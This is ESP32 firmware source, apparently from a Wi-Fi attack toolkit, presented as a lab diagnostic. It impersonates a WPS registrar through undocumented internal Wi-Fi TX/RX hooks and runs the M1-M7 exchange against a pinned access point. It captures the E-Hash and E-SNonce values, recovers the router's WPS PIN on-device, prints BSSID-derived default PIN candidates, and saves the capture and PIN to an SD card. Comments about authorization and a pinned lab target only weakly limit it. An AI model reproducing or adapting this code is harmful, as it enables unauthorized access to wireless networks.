// Gate 3: attempt one live M1-M7 WPS exchange using the undocumented,
// internal esp_wifi_internal_reg_rxcb (RX) and esp_wifi_internal_tx (TX)
// primitives, driving cr::WpsNativeRegistrar (host-tested protocol/crypto
// engine; see tests/run-wps-native-registrar.sh). This is a disposable
// diagnostic build, not production code, and it is NOT wired into the main
// firmware.
//
// What this does, and nothing else:
//   - Normal, stock Arduino WiFi.begin() STA association to one compile-
//     time pinned SSID/BSSID/channel (same as lab/associated-eapol-rx).
//   - Registers esp_wifi_internal_reg_rxcb(WIFI_IF_STA, ...) and, for each
//     Ethernet-encapsulated EtherType-0x888e frame it delivers, hands the
//     EAPOL bytes (stripping the assumed 14-byte Ethernet header) to
//     WpsNativeRegistrar::receive() from the main loop task (the callback
//     itself only copies into a single-slot mailbox; see rxPending below).
//   - WpsNativeRegistrar drives: EAPOL-Start -> Identity-Response -> (M1) a
//     real DH keypair + key derivation + a real M2 -> (M3) capture of
//     E-Hash1/E-Hash2 and a real M4 with a fixed, never-searched PIN-half
//     guess -> (M5) capture of E-SNonce1 -> a real M6 -> (M7) capture of
//     E-SNonce2, then deliberate stop. It never builds M8 (see
//     cr/wps_native_registrar.h for why). No PIN *search* happens on this
//     device at any point; see the header comment for exactly what it does
//     send and why that's safe to do without knowing the real PIN.
//   - Sends outbound frames via esp_wifi_internal_tx(WIFI_IF_STA, ...),
//     wrapping WpsNativeRegistrar's EAPOL bytes in an assumed Ethernet-II
//     header (dst=pinned BSSID, src=own STA MAC, ethertype=0x888e).
//   - On completion, prints whatever capture was obtained and, if both
//     E-SNonce halves were captured, immediately runs cr::ClassicPinRecovery
//     on-device (bounded, offline, ~11,000 total candidates -- fast) and
//     prints the recovered 8-digit PIN if found. Writes both the raw
//     capture and (if recovered) the PIN to the SD card at
//     /cardreaver/native-registrar-capture.txt, so a run doesn't depend on
//     copying serial output by hand. Then performs full teardown
//     (unregister callback, disconnect, WiFi off, unmount SD). It never
//     attempts to restore a prior internal RX callback; see
//     docs/associated-eapol.md's "Unresolved primitives" item 3.
//
// What this explicitly does NOT establish, same caveats as gates 1-2:
//   - Whether esp_wifi_internal_reg_rxcb/esp_wifi_internal_tx actually
//     deliver/accept EAPOL on an associated STA at all, whether they
//     disrupt the stock supplicant, or whether the assumed Ethernet-II
//     encapsulation on either direction is correct. All of that is
//     unverified until a physical run.
//   - Whether any particular AP's enrollee implementation accepts M2 and
//     proceeds at all, or is vulnerable in the way M4-M7 probe for
//     (revealing E-SNonce regardless of the guessed PIN half); both are
//     AP-implementation-dependent and have no software-only answer.
//   - Correctness of the WSC attribute content beyond "parses back as
//     valid with a correct Authenticator", which is what
//     tests/wps_native_registrar_tests.cpp verifies on the host. Real-AP
//     acceptance of the exact attribute set is untested.
//
// Build only: `pio run -e native_registrar` from this directory. Do not
// `pio run -t upload` outside an authorized, isolated lab session.

#include <Arduino.h>
#include <SD.h>
#include <SPI.h>
#include <WiFi.h>
#include <esp_private/wifi.h>
#include <atomic>
#include <cstdio>
#include <cstring>
#include <string>

#include "cr/default_pin_candidates.h"
#include "cr/vendor_id.h"
#include "cr/wps_classic_pin_recovery.h"
#include "cr/wps_mbedtls.h"
#include "cr/wps_native_registrar.h"

using cr::Bssid;
using cr::ClassicPinRecovery;
using cr::ClassicPinRecoveryStatus;
using cr::WpsBytes;
using cr::WpsMbedtlsRngFn;
using cr::WpsNativeRegistrar;
using cr::WpsNativeTransport;
using cr::WpsSessionState;

// Replace all four of these with one explicitly authorized lab AP and
// network before building for a physical run.
static const char kLabSsid[] = "REPLACE_BEFORE_BUILD_SSID";
static const char kLabPassword[] = "REPLACE_BEFORE_BUILD_PASSWORD";
static constexpr uint8_t kAllowedBssid[6] = {0x02, 0x00, 0x00, 0x00, 0x00, 0x01};
static constexpr int32_t kAllowedChannel = 6;

static constexpr uint32_t kAssociateTimeoutMs = 8000;
static constexpr uint32_t kExchangeDeadlineMs = 15000;  // M1-M7 is more round trips than M1-M3.
static constexpr size_t kSerialBytesPerLoop = 16;
static constexpr size_t kMaxFrameBytes = 1500;

// Cardputer ADV microSD SPI pins, same as src/sd_store.cpp.
constexpr int kSdClk = 40;
constexpr int kSdMiso = 39;
constexpr int kSdMosi = 14;
constexpr int kSdCs = 12;
constexpr const char* kCapturePath = "/native-registrar-capture.txt";
static SPIClass gSdSpi(FSPI);

enum class State : uint8_t { Inert, Associating, Exchanging };
static std::atomic<State> gState{State::Inert};
static std::atomic<bool> gRxPending{false};
static uint8_t gRxBuffer[kMaxFrameBytes];
static size_t gRxLen = 0;
static char gLine[64] = {};
static size_t gLineLength = 0;
static bool gLineOverflow = false;
static uint32_t gStageDeadline = 0;
static bool gRxcbRegistered = false;

static int esp32RandomRng(void*, unsigned char* buf, size_t len) {
    size_t i = 0;
    while (i < len) {
        const uint32_t r = esp_random();
        const size_t n = (len - i) < 4 ? (len - i) : 4;
        std::memcpy(buf + i, &r, n);
        i += n;
    }
    return 0;
}

class EspNativeTransport : public WpsNativeTransport {
public:
    bool send_eapol(const Bssid& peer, WpsBytes serialized_eapol) override {
        if (serialized_eapol.size + 14 > sizeof(buffer_)) return false;
        uint8_t own_mac[6] = {};
        WiFi.macAddress(own_mac);
        std::memcpy(buffer_, peer.octets, 6);       // dst = pinned AP BSSID
        std::memcpy(buffer_ + 6, own_mac, 6);        // src = our own STA MAC
        buffer_[12] = 0x88; buffer_[13] = 0x8e;       // EtherType: EAPOL
        std::memcpy(buffer_ + 14, serialized_eapol.data, serialized_eapol.size);
        const uint16_t total = static_cast<uint16_t>(14 + serialized_eapol.size);
        const int rc = esp_wifi_internal_tx(WIFI_IF_STA, buffer_, total);
        if (rc != 0) Serial.printf("esp_wifi_internal_tx failed: %d\n", rc);
        return rc == 0;
    }

private:
    uint8_t buffer_[kMaxFrameBytes] = {};
};

static EspNativeTransport gTransport;
static WpsNativeRegistrar gRegistrar(gTransport, &cr::wps_mbedtls_hmac_sha256,
                                     &cr::wps_mbedtls_dh_group5_sha256, &esp32RandomRng, nullptr,
                                     &cr::wps_mbedtls_aes_cbc);

// Driver-task callback: copy only, no processing, no Serial I/O, no
// allocation. Overwrites a still-pending slot rather than queuing -- this
// protocol is strictly one-request-at-a-time, so dropping an overlapping
// arrival is an accepted, documented limitation of this bounded experiment.
static esp_err_t receiveInternal(void* buffer, uint16_t len, void* eb) {
    if (gState.load(std::memory_order_acquire) == State::Exchanging &&
        buffer != nullptr && len >= 14) {
        const auto* f = static_cast<const uint8_t*>(buffer);
        const uint16_t ethertype = static_cast<uint16_t>(f[12]) << 8 | f[13];
        const size_t eapol_len = static_cast<size_t>(len) - 14;
        if (ethertype == 0x888e && eapol_len <= sizeof(gRxBuffer) &&
            !gRxPending.load(std::memory_order_acquire)) {
            std::memcpy(gRxBuffer, f + 14, eapol_len);
            gRxLen = eapol_len;
            gRxPending.store(true, std::memory_order_release);
        }
    }
    if (eb != nullptr) esp_wifi_internal_free_rx_buffer(eb);
    return ESP_OK;
}

static void printHex(const char* label, const uint8_t* data, size_t len) {
    Serial.print(label);
    Serial.print('=');
    for (size_t i = 0; i < len; ++i) Serial.printf("%02x", data[i]);
    Serial.println();
}

static void appendHexLine(String& text, const char* label, const uint8_t* data, size_t len) {
    text += label;
    text += '=';
    char byte[3];
    for (size_t i = 0; i < len; ++i) {
        std::snprintf(byte, sizeof(byte), "%02x", data[i]);
        text += byte;
    }
    text += '\n';
}

// Writes `text` to the SD card at kCapturePath, mounting and unmounting
// just for this one write (this lab has no other SD use). Returns false
// without disturbing the main exchange on any SD failure -- a missing or
// unmountable card must never be treated as a protocol error.
static bool writeCaptureToSd(const String& text) {
    gSdSpi.begin(kSdClk, kSdMiso, kSdMosi, kSdCs);
    if (!SD.begin(kSdCs, gSdSpi, 25000000)) {
        Serial.println("SD: mount failed; capture was still printed above");
        return false;
    }
    bool ok = false;
    File f = SD.open(kCapturePath, FILE_WRITE, true);
    if (f) {
        ok = f.print(text) == text.length();
        f.close();
    }
    SD.end();
    if (!ok) Serial.println("SD: write failed; capture was still printed above");
    else Serial.printf("SD: capture written to %s\n", kCapturePath);
    return ok;
}

static void printCaptureIfAny() {
    const auto& c = gRegistrar.capture();
    if (!c.have_pke || !c.have_pkr || !c.have_e_hash1 || !c.have_e_hash2) {
        Serial.println("no complete capture (stopped before M3, or M3 rejected)");
        return;
    }
    // AuthKey is derived material needed by the offline recovery paths; it
    // is not a PIN. auth_key() survives the terminal transition
    // specifically so it can be read here (see cr::WpsNativeRegistrar's
    // class comment); nothing clears it on this device afterward, so treat
    // this serial log and the SD file like the capture itself.
    String text;
    text += "CARDREAVER-PIXIE-CAPTURE-1\n";
    appendHexLine(text, "auth_key", gRegistrar.auth_key(), 32);
    appendHexLine(text, "pke", c.pke, sizeof(c.pke));
    appendHexLine(text, "pkr", c.pkr, sizeof(c.pkr));
    appendHexLine(text, "e_hash1", c.e_hash1, sizeof(c.e_hash1));
    appendHexLine(text, "e_hash2", c.e_hash2, sizeof(c.e_hash2));
    Serial.print(text);
    Serial.println("(the above, as-is, is a CARDREAVER-PIXIE-CAPTURE-1 fixture for "
                   "cr::check_pixie_capture / cr::PixieRecovery)");

    if (c.have_e_snonce1 && c.have_e_snonce2) {
        String classic = "CARDREAVER-CLASSIC-CAPTURE-1\n";
        appendHexLine(classic, "auth_key", gRegistrar.auth_key(), 32);
        appendHexLine(classic, "pke", c.pke, sizeof(c.pke));
        appendHexLine(classic, "pkr", c.pkr, sizeof(c.pkr));
        appendHexLine(classic, "e_hash1", c.e_hash1, sizeof(c.e_hash1));
        appendHexLine(classic, "e_hash2", c.e_hash2, sizeof(c.e_hash2));
        appendHexLine(classic, "e_snonce1", c.e_snonce1, sizeof(c.e_snonce1));
        appendHexLine(classic, "e_snonce2", c.e_snonce2, sizeof(c.e_snonce2));
        Serial.print(classic);
        text += classic;

        // Both E-SNonce halves were revealed, so recovery is entirely
        // offline arithmetic from here (~11,000 candidates total): run it
        // immediately rather than making the operator copy the capture
        // elsewhere. See cr/wps_classic_pin_recovery.h for why this is safe
        // to run unconditionally (no RF, no retry, no PIN submission).
        ClassicPinRecovery recovery;
        if (recovery.start(std::string(classic.c_str()), &cr::wps_mbedtls_hmac_sha256) ==
            ClassicPinRecoveryStatus::Running) {
            ClassicPinRecoveryStatus status = ClassicPinRecoveryStatus::Running;
            while (status == ClassicPinRecoveryStatus::Running) status = recovery.tick(64);
            if (status == ClassicPinRecoveryStatus::Match) {
                Serial.printf("recovered PIN: %s\n", recovery.pin());
                text += "recovered_pin=";
                text += recovery.pin();
                text += '\n';
            } else if (status == ClassicPinRecoveryStatus::NoMatch) {
                Serial.println("classic PIN recovery: no match in the full search space "
                               "(E-SNonce capture may not correspond to this E-Hash, or "
                               "this AP is not vulnerable this way)");
            } else {
                Serial.println("classic PIN recovery: crypto error");
            }
        } else {
            Serial.println("classic PIN recovery: capture rejected by parser (unexpected)");
        }
    } else {
        Serial.println("no E-SNonce capture (stopped before M5/M7, or rejected); "
                       "only the offline Pixie Dust (zero-nonce) path applies");
    }

    writeCaptureToSd(text);
}

static void teardown(const char* why) {
    const WpsSessionState final_state = gRegistrar.state();
    if (gRxcbRegistered) {
        esp_wifi_internal_reg_rxcb(WIFI_IF_STA, nullptr);
        gRxcbRegistered = false;
    }
    gRegistrar.cancel();
    WiFi.disconnect(true, false);
    WiFi.mode(WIFI_OFF);
    Serial.printf("stopped (%s); final registrar state=%d\n", why,
                 static_cast<int>(final_state));
    printCaptureIfAny();
    gState.store(State::Inert, std::memory_order_release);
}

static void formatStartCommand(char* out, size_t capacity) {
    std::snprintf(out, capacity, "start %s %02X:%02X:%02X:%02X:%02X:%02X %ld",
                 kLabSsid, kAllowedBssid[0], kAllowedBssid[1], kAllowedBssid[2],
                 kAllowedBssid[3], kAllowedBssid[4], kAllowedBssid[5],
                 static_cast<long>(kAllowedChannel));
}

static bool startAssociation() {
    if (gState.load(std::memory_order_acquire) != State::Inert) return false;
    Bssid peer;
    std::memcpy(peer.octets, kAllowedBssid, 6);
    // OUI-only lookup: this lab has no beacon/WPS-IE capture of its own, so
    // there is no advertised Manufacturer string to prefer. See
    // cr/vendor_id.h -- this identifies the OUI's registrant, which may be
    // a Wi-Fi module vendor rather than the router's own brand, and is
    // identity information only, never a vulnerability claim.
    const auto vendor = cr::identify_vendor_by_oui(peer);
    if (vendor.known) Serial.printf("OUI vendor lookup: %s\n", vendor.vendor);
    else Serial.println("OUI vendor lookup: not in this project's small curated table");

    // Informational only: candidate default PINs computed purely from the
    // BSSID, per cr/default_pin_candidates.h. No PIN is submitted anywhere
    // by printing this -- it is a lead for you to check by hand (e.g.
    // against this device's actual make/model), not a claim this device
    // uses either algorithm.
    for (const auto& candidate : cr::default_pin_candidates(peer)) {
        Serial.printf("default PIN candidate [%s]: %s (%s)\n", candidate.algorithm,
                      candidate.pin.c_str(), candidate.source);
    }

    WiFi.mode(WIFI_STA);
    WiFi.begin(kLabSsid, kLabPassword, kAllowedChannel, kAllowedBssid, true);
    gState.store(State::Associating, std::memory_order_release);
    gStageDeadline = millis() + kAssociateTimeoutMs;
    Serial.println("associating to pinned lab BSSID/channel...");
    return true;
}

void setup() {
    Serial.begin(115200);
    Serial.println("native registrar lab: inert; attempts a real M1-M7 exchange only");
    char cmd[96];
    formatStartCommand(cmd, sizeof(cmd));
    Serial.print("compile-time authorized start command: ");
    Serial.println(cmd);
    Serial.println("type cancel during association or exchange to stop early");
}

void loop() {
    for (size_t consumed = 0; consumed < kSerialBytesPerLoop && Serial.available() > 0; ++consumed) {
        const int c = Serial.read();
        if (c < 0) break;
        if (c == '\n') {
            if (!gLineOverflow) {
                if (gLineLength && gLine[gLineLength - 1] == '\r') --gLineLength;
                gLine[gLineLength] = '\0';
                if (std::strcmp(gLine, "cancel") == 0) {
                    if (gState.load(std::memory_order_acquire) != State::Inert) teardown("cancelled");
                } else {
                    char expected[96];
                    formatStartCommand(expected, sizeof(expected));
                    if (gState.load(std::memory_order_acquire) == State::Inert &&
                        std::strcmp(gLine, expected) == 0) {
                        startAssociation();
                    } else {
                        Serial.println("rejected; exact allowlisted start command required, or already running");
                    }
                }
            } else {
                Serial.println("rejected; command too long");
            }
            gLineLength = 0;
            gLineOverflow = false;
        } else if (!gLineOverflow) {
            if (c == 0 || gLineLength + 1 >= sizeof(gLine)) gLineOverflow = true;
            else gLine[gLineLength++] = static_cast<char>(c);
        }
    }

    const State s = gState.load(std::memory_order_acquire);
    if (s == State::Associating) {
        if (WiFi.status() == WL_CONNECTED) {
            if (esp_wifi_internal_reg_rxcb(WIFI_IF_STA, &receiveInternal) != ESP_OK) {
                Serial.println("esp_wifi_internal_reg_rxcb failed");
                teardown("rxcb-register-failed");
                return;
            }
            gRxcbRegistered = true;
            Bssid peer;
            std::memcpy(peer.octets, kAllowedBssid, 6);
            gState.store(State::Exchanging, std::memory_order_release);
            gRegistrar.start(peer, millis(), kExchangeDeadlineMs);
            Serial.println("associated; attempting M1-M7 exchange for up to 15 seconds");
        } else if (static_cast<int32_t>(millis() - gStageDeadline) >= 0) {
            teardown("association-timeout");
        }
    } else if (s == State::Exchanging) {
        if (gRxPending.load(std::memory_order_acquire)) {
            Bssid peer;
            std::memcpy(peer.octets, kAllowedBssid, 6);
            const WpsSessionState result = gRegistrar.receive(peer, gRxBuffer, gRxLen, millis());
            gRxPending.store(false, std::memory_order_release);
            if (result == WpsSessionState::Cancelled || result == WpsSessionState::ProtocolError ||
                result == WpsSessionState::TransportError || result == WpsSessionState::Timeout ||
                result == WpsSessionState::Disconnected) {
                teardown("exchange-finished");
                return;
            }
        }
        gRegistrar.tick(millis());
        if (gRegistrar.state() == WpsSessionState::Timeout) {
            teardown("exchange-timeout");
        } else if (WiFi.status() != WL_CONNECTED) {
            teardown("disconnected");
        }
    }
}
